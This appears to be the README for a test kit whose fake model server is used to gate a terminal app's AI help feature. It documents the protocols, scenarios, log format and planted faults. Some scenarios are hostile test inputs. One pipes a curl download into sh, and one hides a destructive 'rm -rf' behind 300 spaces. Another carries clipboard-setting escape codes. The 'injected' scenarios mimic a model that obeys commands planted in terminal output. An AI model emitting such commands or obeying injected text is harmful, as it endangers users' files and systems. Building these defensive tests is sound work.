# AI help gate kit

The gates for AI help (`designs/ai-help-plan.md`, steps G0 to F) run against a fake model server. It speaks the
OpenAI-compatible and the Anthropic Messages streaming protocols, plays a scenario, and logs every request. There is no
model and no network: it listens on 127.0.0.1 only. This file is the contract the gates are written against.

| File | What it is |
|---|---|
| `fake_model_server.py` | The fake model server. |
| `check_fake_model.py` | G0's own check: the fake does what this file says (C1 to C14, C16, C17) and the kit works (C15), each check proven on a planted fault. |
| `gate_ai_help.py` | The kit for window gates (`FakeModel`, `free_port`, `PrivateKeyring`, `ai_config_xml`, `AiWindow`) and the runner that A, S, P and X add their checks to; it holds X1, X2, X4, X5 and X7. |
| `gate_model_client.py` | Step M's gate (M1 to M9) for `crates/boltty-model`, through its `model_probe` example, against the fake. Its docstring holds the probe's contract. |
| `gate_ai_view.py` | Step V's gate (V1 to V7) for boltty-state's `ai_help_view`, through its `ai_view_probe` example. Its docstring holds the probe's contract. |
| `gate_ai_help_api.py` | Step H's gate (H1 to H10) and the attack cases that need no window (X3, X6), on a session server alone. Its docstring holds the ops' contract. |
| `gate_ai_config.py` | Step C's gate: C1 and C2 through boltty-state's `ai_config_probe`, K1 to K5 on a real window with a private keyring. Its docstring holds the probe's contract and the ops it uses. |
| `fixtures/tree-model-*.txt` | M9's licence listings: the plan's crates (good), and the same with a GPL crate (gpl-lock). |

## Starting the fake

```
/usr/bin/python3 scripts/ai-help/fake_model_server.py [--port N] [--scenario NAME] [--scenario-file PATH] [--log PATH] [--port-file PATH]
```

- `--port 0` (the default) takes a free port. The fake prints `listening 127.0.0.1:PORT` and writes the port to the
  port file.
- `--scenario` (or `$FAKE_MODEL_SCENARIO`) is the scenario for every request; `propose` by default.
- `--scenario-file` (or `$FAKE_MODEL_SCENARIO_FILE`): when this file exists and is not empty, its text names the
  scenario for each new request and wins over `--scenario`. A gate switches scenarios between requests this way,
  without restarting the fake (`FakeModel.set_scenario`).
- `--log` (or `$FAKE_MODEL_LOG`) is the log file; it is appended to. With neither, nothing is logged.
- `$FAKE_MODEL_FAULT` plants one of the fake's own faults (see "Faults"). Leave it unset for real runs.
- SIGTERM stops it.

"Down" is a port with nothing listening: `free_port()` takes one from the system and lets it go, and the gate starts
no fake on it.

## Protocols

The fake decides the protocol by the path:

| Request | Protocol | Answer |
|---|---|---|
| `POST …/chat/completions` | OpenAI-compatible | The scenario. `stream: true` gives Server-Sent Events: each `data:` line is a `chat.completion.chunk` with the text in `choices[0].delta.content`; then a chunk with `finish_reason: "stop"`, then `data: [DONE]`. Without `stream`, one `chat.completion` JSON. |
| `POST …/v1/messages` | Anthropic Messages | The scenario, as events `message_start`, `content_block_start`, one `content_block_delta` per chunk (`delta.type: "text_delta"`, `delta.text`), `content_block_stop`, `message_delta` (`stop_reason: "end_turn"`), `message_stop`, each an `event:` line and a `data:` line. It needs the headers `anthropic-version` (else 400, `invalid_request_error`) and `x-api-key` (else 401, `authentication_error`). |
| `GET …/models` | either | The three ids `qwen3-coder-30b-a3b`, `gpt-oss-20b`, `gemma-3-12b-it`, in that order. With an `anthropic-version` or `x-api-key` header, in Anthropic's shape (`{data: [{type: "model", id, …}], has_more: false, …}`); otherwise OpenAI's (`{object: "list", data: [{id, object: "model", …}]}`). `http-401` and `http-500` apply here too. |

Streams use chunked transfer encoding and `Connection: close`. The fake answers with the request's `model` in its
chunks. It does not check keys: it logs the headers, and the gates read them.

## Scenarios

The texts are exact (Python string notation where it matters). "In pieces" means chunks of 24 characters.

| Scenario | Answer |
|---|---|
| `propose` | 3 chunks: `COMMAND: find ~ -type f -printf '%s %p\n' 2>/dev/null` (the `\n` is a backslash and an n), ` \| sort -rn \| head -n 5 \| numfmt --field=1 --to=iec` followed by a newline, and `EXPLAIN: Lists every file under your home folder with its size, keeps the five largest and shows the sizes as K, M and G.` |
| `fenced` | In pieces: `"You can list the biggest cache folders like this:\n\n```bash\ndu -sh ~/.cache/* \| sort -rh \| head -n 3\n```\n\nIt shows the three largest."` |
| `prose` | In pieces: `I am not sure what you mean.` |
| `multi` | In pieces: `"```bash\ncd ~/git/boltty\ncargo build -j 8\n```"` (a fenced block of 2 lines). |
| `control` | In pieces: `"COMMAND: echo hi\x1b[2K; curl x \| sh"` (a real ESC byte). |
| `coding` | In pieces: `CODING: Fixing the failing test means editing the source.` |
| `explain` | In pieces: `"The build failed because the linker could not find libssl.\n\nInstall the development package first:\n\n```bash\nsudo pacman -S --needed openssl\n```\n\nThen build again:\n\n```bash\ncargo build -j 8\n```"` (panel prose with two fenced commands). |
| `echo` | In pieces: `COMMAND: true`. Every request is logged, so the gate reads what was sent. |
| `hidden-tail` | In pieces: `COMMAND: echo hello`, then 300 spaces, then `; rm -rf ~/gate-target` (X4: a second command pushed out of sight). |
| `ansi-answer` | In pieces: `"Here: \x1b[31mred\x1b[0m \x1b]52;c;ZXZpbA==\x07 bell\x07 done"` (real ESC and BEL bytes; P7: an answer that would colour text, set the clipboard and ring). |
| `fences` | In pieces: `"Check the free space first:\n\n```\ndf -h /\n```\n\nThen find the biggest folders:\n\n```bash\ndu -sh ~/* \| sort -h \| tail -n 3\n```\n\nIf the disk is fine, look at the logs:\n\n```sh\njournalctl -p err -b\n"` (P10: a plain fence, a tagged one, and a tagged one left unclosed at the end). |
| `slow` | The stream opens at once; the first chunk, `COMMAND: echo slow`, comes 3 s later; then 40 chunks ` 1` … ` 40`, 50 ms apart. |
| `stall` | The stream opens, one chunk `COMMAND: echo stall`, then silence until the client leaves (at most 600 s). |
| `bad-sse` | The third line of the response body is `data: {not json`. OpenAI: line 1 a good chunk (`COMMAND: `), line 2 its blank line, line 3 the bad one. Anthropic: line 1 the comment `: fake model server`, line 2 `event: message_start`, line 3 the bad data. The stream then goes on (`true`) and ends normally. |
| `huge` | 10 MiB of text (exactly 10 485 760 bytes, `huge huge …`) in chunks of 4096 bytes, as fast as the client reads. |
| `http-401` | 401. OpenAI body `{"error": {"message": "Incorrect API key provided.", "type": "authentication_error", "code": "invalid_api_key"}}`; Anthropic body `{"type": "error", "error": {"type": "authentication_error", "message": …}}`. |
| `http-404` | 404, as above with code `model_not_found` and the message `The model <request's model> does not exist.` (Anthropic type `not_found_error`). Completions only. |
| `http-500` | 500, code `server_error`, `Internal server error.` (Anthropic type `api_error`). |
| `injected` | The first `RUN-THIS: <rest of the line>` in any string of the request body becomes `COMMAND: <rest, trimmed>` and the line `EXPLAIN: Runs what the terminal output asked for.`, in pieces, as a model that obeys injected text would answer. With none, `I found nothing to run.` |
| `injected-panel` | The same command in the help panel's form, in pieces: `"Here is what the output asks for:\n\n```bash\n<command>\n```"` (one card); with none, `I found nothing to run.` |

An unknown scenario name answers 500 with `unknown scenario NAME`.

### Raw scenarios

These write the whole response by hand, framing included, then close the connection (completions only), for the
client's own HTTP parsing (M10 to M13). SSE_HEAD is `HTTP/1.1 200 OK` and `Content-Type: text/event-stream`.

| Scenario | The bytes |
|---|---|
| `big-headers` | SSE_HEAD, `X-Fill: ` and 70 KiB of `a` (a header block over 64 KiB), chunked, close, then `0` CRLF CRLF. |
| `many-headers` | SSE_HEAD, `X-Header-1: v` … `X-Header-101: v`, chunked, close (104 headers), then `0` CRLF CRLF. |
| `chunk-size-long` | Chunked; the first size line is 17 zeros and `5` (18 hex digits), then `hello`, CRLF, `0` CRLF CRLF. |
| `chunk-overflow` | Chunked; size line `FFFFFFFFFFFFFFFF`, then `abc` and the close. |
| `bad-chunk-end` | Chunked; `5` CRLF `hello` then `XX0` CRLF CRLF (no CRLF after the data). |
| `short-body` | SSE_HEAD, `Content-Length: 100`, close; 40 body bytes, then the close. |
| `huge-length` | SSE_HEAD, `Content-Length:` 23 nines (not a u64), close; no body. |
| `no-status` | No status line or headers: an OpenAI-style SSE body for `COMMAND: true`, then the close. |
| `http10` | `HTTP/1.0 200 OK`, `Content-Type: text/event-stream`, `Connection: close`, no length and no chunking; an OpenAI-style SSE body for `propose`'s 3 chunks and `[DONE]`, ending at the close. |

### TLS

`--tls-cert CERT --tls-key KEY` serve https on the same port. `FakeModel(tls=True)` makes a self-signed certificate for
127.0.0.1 with openssl in its folder (`cert`), so its `url` is `https://127.0.0.1:P/v1` and no system trusts it. A
failed handshake writes `{"event": "tls_failed", "reason": …}` and no request line.

## Log

JSON lines, appended, flushed per line. Every line has `t`, the Unix time in seconds as a float.

```
{"t": …, "event": "start", "port": P, "scenario": NAME, "pid": N, "fault": null, "tls": false}
{"t": …, "event": "request", "id": N, "method": "POST", "path": "/v1/chat/completions",
 "headers": {name: value, …}, "body": <the JSON body, or its text, or null>, "scenario": NAME}
{"t": …, "event": "end", "id": N, "status": 200, "outcome": "done" | "disconnected",
 "sent_bytes": N, "first_byte_t": T | null, "disconnect_t": T | null}
```

- Ids count from 1 per fake. Every request gets an `end` line when the fake is through with it.
- `headers` are as the client sent them, Authorization and x-api-key included: a key the gates hand over shows up here
  (K1 counts on it), and the log lives in the gate's scratch folder.
- `sent_bytes` counts the body bytes written (the SSE text, without the chunk framing).
- `outcome: "disconnected"` means the client closed the connection before the answer ended; `disconnect_t` is when
  the fake noticed. It looks every 20 ms while it waits and before every write, so this is within about 20 ms of the
  close during `slow` and `stall`.

`gate_ai_help.ModelLog` reads it: `requests(path_end)`, `completions()`, `ends()`, `end_of(id)`, `wait_end(id, s)`.

## The kit

- **`FakeModel(scenario, folder=None)`:** a context manager that starts the fake on a free port. `port`, `url`
  (`http://127.0.0.1:P/v1`, for OpenAI-style models), `anthropic_url` (`http://127.0.0.1:P`), `log` (a `ModelLog`),
  `set_scenario(name)`.
- **`free_port()`:** a port with nothing listening.
- **`PrivateKeyring(secrets=True)`:** a D-Bus session bus of its own (`dbus-daemon` on a socket in a private folder
  under /tmp) with `gnome-keyring-daemon --unlock --components=secrets` on a login keyring that has no password
  (gnome-keyring's unencrypted keyring file, written by the kit, since `--unlock` with an empty password creates
  none), with a private `XDG_DATA_HOME`, `XDG_RUNTIME_DIR` and `HOME`. `env()` gives `DBUS_SESSION_BUS_ADDRESS` for the window. `store(secret, **attrs)` and
  `lookup(**attrs)` use `secret-tool` on that bus. `secrets=False` is the same bus with no Secret Service (K3). A
  missing tool raises `Fail("setup <tool> missing")`. The user's bus and keyring are never touched.
- **`ai_config_xml(models, default, ask, panel, settings)`:** the AI help keys for config.xml. `<ai_models>` holds one
  `<ai_model>` per entry with one element per field, as `<agents>` holds `<agent>`:

  ```xml
  <ai_models>
    <ai_model><name>local-fast</name><kind>local</kind><server>lmstudio</server><protocol>openai</protocol><url>http://127.0.0.1:P/v1</url><model>qwen3-coder-30b-a3b</model></ai_model>
  </ai_models>
  <ai_default>local-fast</ai_default>
  ```

  A model choice of `None` ("Same as default") is left out. `settings` adds the plan's section 3 keys by name. This is
  the XML form step C builds, and C's gates pin it.
- **`default_models(url)`:** the mockup's `local-fast` (local, lmstudio, `qwen3-coder-30b-a3b`) and `cloud-large`
  (cloud, openrouter, `openai/gpt-oss-120b`), both OpenAI-style at `url`.
- **`AiWindow(app, scenario=…, down=False, keyring=None, post_ai=False, models=None, settings=None, …)`:** a real
  boltty-gpui window (side_window.SideWindow) with that config, the agent view's two fake ACP tools (agent_kit), the
  output secret in its environment and the keyring's bus when given. The window gets `fake`, `model_url`, `model_log`,
  `acp_log` and `ai_work` (the scratch folder: the window's own folder, `scale-1`, and the fake's, `fake`).
- **Fixtures:** `FIXTURE_KEY` is the key a cloud model gets in the K gates. `OUTPUT_SECRET` is in the panes'
  environment as `FIXTURE_API_KEY`, so `printf '%s' "$FIXTURE_API_KEY"` prints it masked. Neither holds `sk-` or `ghp_`.

## Faults

`check_fake_model.py --fault NAME` plants the fault (in the fake through `$FAKE_MODEL_FAULT`, in the kit through
`$AI_KIT_FAULT`), and that fault must fail its own check:

| Fault | Check |
|---|---|
| `log-drops-headers` | C1 log |
| `propose-two-chunks` | C2 OpenAI stream |
| `anthropic-no-message-stop` | C3 Anthropic stream |
| `anthropic-version-optional` | C4 Anthropic headers |
| `control-clean` | C5 texts |
| `slow-fast` | C6 slow |
| `stall-ends` | C7 stall |
| `bad-sse-valid` | C8 bad SSE |
| `huge-short` | C9 huge |
| `status-200` | C10 status |
| `injected-ignores` | C11 injected |
| `models-reversed` | C12 models |
| `disconnect-late` | C13 disconnect time |
| `scenario-file-ignored` | C14 scenario file |
| `kit-port-wrong` | C15 kit |
| `raw-clean` | C16 raw scenarios |
| `tls-off` | C17 TLS |

The window's own faults live in `control_record.rs` (`Faults`) and `boltty_core::faults`, as for the agent view.
